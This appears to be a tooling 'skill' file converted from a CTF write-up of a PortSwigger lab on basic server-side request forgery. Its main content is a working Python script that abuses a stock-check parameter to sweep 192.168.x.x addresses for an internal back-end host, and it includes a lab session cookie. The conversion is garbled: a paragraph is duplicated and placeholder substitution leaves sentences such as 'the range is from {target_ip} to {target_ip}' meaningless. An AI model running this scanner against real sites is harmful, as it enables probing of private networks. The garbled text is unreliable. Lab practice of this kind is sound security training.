---
id: challenge-basic-ssrf-against-another-back-end-system-e0dfa4
name: Basic SSRF against another back-end system
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Basic SSRF against another back-end system! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [basic ssrf against another back-end system, ssrf, unknown, basic, another, back-end, system]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-6a398421daac
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Basic SSRF against another back-end system

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-6a398421daac.json` (`TECH-8A5B7420A14DE0DC`)
**Source validation:** `imported`

## When to use

- Basic SSRF against another back-end system
- ssrf
- Unknown

## Steps

### 1. Exploitation

Home page: In the previous lab, we found that there is a Server-Side Request Forgery(SSRF) vulnerability in the stock check functionality: When we clicked the Check stock button, it'll send a POST request to /product/stock, with parameter stockApi, and the value is interesting: URL decoded: As you can see, it's fetching data from an internal system. Note: IPv4 class C private IP address range is from {target_ip} to {target_ip}. Now, what if I change the IP address to {target_ip}? HTTP status Documented artifact: http://{target_ip}:8080/product/stock/check?productId=1&storeId=1

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Request-Forgery] └─# python3 ssrf_priv_ip.py [+] Found valid internal IP addres: {target_ip}

### 2. Exploitation (command 2)

Home page: In the previous lab, we found that there is a Server-Side Request Forgery(SSRF) vulnerability in the stock check functionality: When we clicked the Check stock button, it'll send a POST request to /product/stock, with parameter stockApi, and the value is interesting: URL decoded: As you can see, it's fetching data from an internal system. Note: IPv4 class C private IP address range is from {target_ip} to {target_ip}. Now, what if I change the IP address to {target_ip}? HTTP status

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(url, cookie, IP):
    # Exclude IP {target_ip}, which is the stock API address
    if IP == '{target_ip}':
        return

    data = {
        'stockApi': f'http://{IP}:8080/'
    }

    # Send a POST request to /product/stock, and the data is SSRF payload
    postStockStatusCode = requests.post(url, cookies=cookie, data=data).status_code

    # Using \r to clean previous line
    print(f'[*] Trying IP: {IP}', end='\r')

    if postStockStatusCode != 500:
        print(f'[+] Found valid internal IP addres: {IP}')

def main():
    url = 'https://0ac0003804fb904cc09c4fbf00ec00dc.web-security-academy.net/product/stock'
    cookie = {'session': 'SJCJgVBSnjDBYBwoVILv3a5gcV5F2PQ4'}

    # Generate a list of class C IPv4 private IP addresses, from {target_ip} to {target_ip}
    listIPAddress = list()

    for thridOctet in range(256):
        for fourthOctet in range(256):
            listIPAddress.append(f'192.168.{thridOctet}.{fourthOctet}')

    # For each private IP address, spawn a new thread to function sendRequest(url, cookie, IP)
    for IP in listIPAddress:
        thread = Thread(target=sendRequest, args=(url, cookie, IP))
        thread.start()

        # You can adjust how fast of each connection, 0.1s is recommended 
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Server-Side-Request-Forgery] └─# python3 ssrf_priv_ip.py [+] Found valid internal IP addres: {target_ip}

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
